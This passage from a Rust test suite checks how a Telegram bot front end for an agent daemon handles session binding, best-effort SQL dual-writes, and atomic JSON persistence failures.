                    content: "Done.".into(),
                    reasoning_content: None,
                    tool_calls: vec![],
                    pinned: false,
                    origin: None,
                },
                phase: AssistantMessagePhase::Final,
            },
            ProtocolEvent::RunInterrupted {
                session_id: "s1".into(),
                seq: 6,
                created_at: "t".into(),
                reason: Some("operator".into()),
            },
        ]);
        let bot = TelegramBot::new(daemon, &config(vec![1]));

        let (seq, replies) = bot.event_replies_after(10, 0).await.unwrap();

        assert_eq!(seq, 6);
        assert_eq!(replies.len(), 3);
        assert!(replies[0].text.contains("provider timed out"));
        assert!(replies[1].text.contains("Done."));
        assert!(replies[2].text.contains("operator"));
    }

    #[tokio::test]
    async fn session_command_dual_writes_sql_binding() {
        let bot = TelegramBot::new(StubDaemon::new().with_session("s2"), &config(vec![1]));

        bot.handle(TelegramUpdate::Message {
            user_id: 1,
            chat_id: 42,
            text: "/session s2".into(),
        })
        .await
        .unwrap();

        let bindings = bot.daemon.bindings.lock().unwrap();
        assert_eq!(
            bindings.len(),
            1,
            "expected SQL dual-write, got: {bindings:?}"
        );
        assert_eq!(bindings[0].0, "telegram");
        assert_eq!(bindings[0].1, "42");
        assert_eq!(bindings[0].2, "s2");
    }

    #[tokio::test]
    async fn session_command_json_binding_persists_when_sql_dual_write_fails() {
        // SQL is a best-effort dual-write; the JSON binding must survive a
        // daemon SQL failure so the bot can still route messages.
        let path = temp_binding_path("dual-write-fail");
        let daemon = StubDaemon::new()
            .with_session("s2")
            .with_binding_error(DaemonError::Http("simulated SQL outage".into()));
        let bot = TelegramBot::new_with_binding_store(daemon, &config(vec![1]), path.clone());

        let reply = bot
            .handle(TelegramUpdate::Message {
                user_id: 1,
                chat_id: 7,
                text: "/session s2".into(),
            })
            .await
            .unwrap();
        // User-visible reply is the same — failure is best-effort.
        assert!(reply.text.contains("s2"));
        // JSON binding is persisted and survives the SQL failure.
        let persisted = load_telegram_session_bindings(&path).unwrap();
        assert_eq!(persisted.chats.get("7"), Some(&"s2".to_string()));
        // The bot's in-memory view is also active.
        assert_eq!(bot.session_for_chat(7), "s2");
        // And a follow-up message still routes to s2.
        bot.handle(TelegramUpdate::Message {
            user_id: 1,
            chat_id: 7,
            text: "continue".into(),
        })
        .await
        .unwrap();
        let submitted = bot.daemon.submitted.lock().unwrap();
        assert_eq!(
            submitted.last().cloned(),
            Some(("s2".into(), "continue".into()))
        );

        let _ = std::fs::remove_file(path);
    }

    #[tokio::test]
    async fn session_command_reports_error_and_preserves_prior_bindings_on_json_write_failure() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("bindings.json");
        let bot = TelegramBot::new_with_binding_store(
            StubDaemon::new().with_session("s2").with_session("s3"),
            &config(vec![1]),
            path.clone(),
        );

        // First bind chat 10 -> s2 and chat 20 -> s2 successfully.
        let ok = bot
            .handle(TelegramUpdate::Message {
                user_id: 1,
                chat_id: 10,
                text: "/session s2".into(),
            })
            .await
            .unwrap();
        assert!(ok.text.contains("Bound"));
        assert_eq!(bot.session_for_chat(10), "s2");
        let saved_before = load_telegram_session_bindings(&path).unwrap();
        assert_eq!(saved_before.chats.get("10"), Some(&"s2".to_string()));

        // Replace target path with a directory so atomic rename fails deterministically across OSes.
        let backup = dir.path().join("bindings.backup.json");
        std::fs::copy(&path, &backup).unwrap();
        std::fs::remove_file(&path).unwrap();
        std::fs::create_dir(&path).unwrap();

        let reply = bot
            .handle(TelegramUpdate::Message {
                user_id: 1,
                chat_id: 10,
                text: "/session s3".into(),
            })
            .await
            .unwrap();
        assert!(
            reply.text.contains("Could not save session binding"),
            "expected error reply on write failure, got: {}",
            reply.text
        );
        // In-memory binding stays on prior session `s2`, not `s3`.
        assert_eq!(bot.session_for_chat(10), "s2");
        // Follow-up message still routes to prior session `s2`.
        bot.handle(TelegramUpdate::Message {
            user_id: 1,
            chat_id: 10,
            text: "still s2".into(),
        })
        .await
        .unwrap();
        assert_eq!(
            bot.daemon.submitted.lock().unwrap().last().cloned(),
            Some(("s2".into(), "still s2".into()))
        );
        // SQL dual-write was NOT recorded for the uncommitted `s3` binding.
        let bindings = bot.daemon.bindings.lock().unwrap();
        assert!(
            !bindings.iter().any(|(_, _, s)| s == "s3"),
            "failed JSON commit must not dual-write s3 to SQL: {bindings:?}"
        );
        // No leftover temp files in directory.
        let leftovers: Vec<_> = std::fs::read_dir(dir.path())
            .unwrap()
            .filter_map(Result::ok)
            .filter(|e| e.file_name().to_string_lossy().contains(".tmp."))
            .collect();
        assert!(
            leftovers.is_empty(),
            "temp files should be cleaned up: {leftovers:?}"
        );

        // Reloading the prior on-disk snapshot preserves `10 -> s2`.
        let reloaded = TelegramBot::new_with_binding_store(
            StubDaemon::new().with_session("s2"),
            &config(vec![1]),
            backup,
        );
        assert_eq!(reloaded.session_for_chat(10), "s2");
    }
}
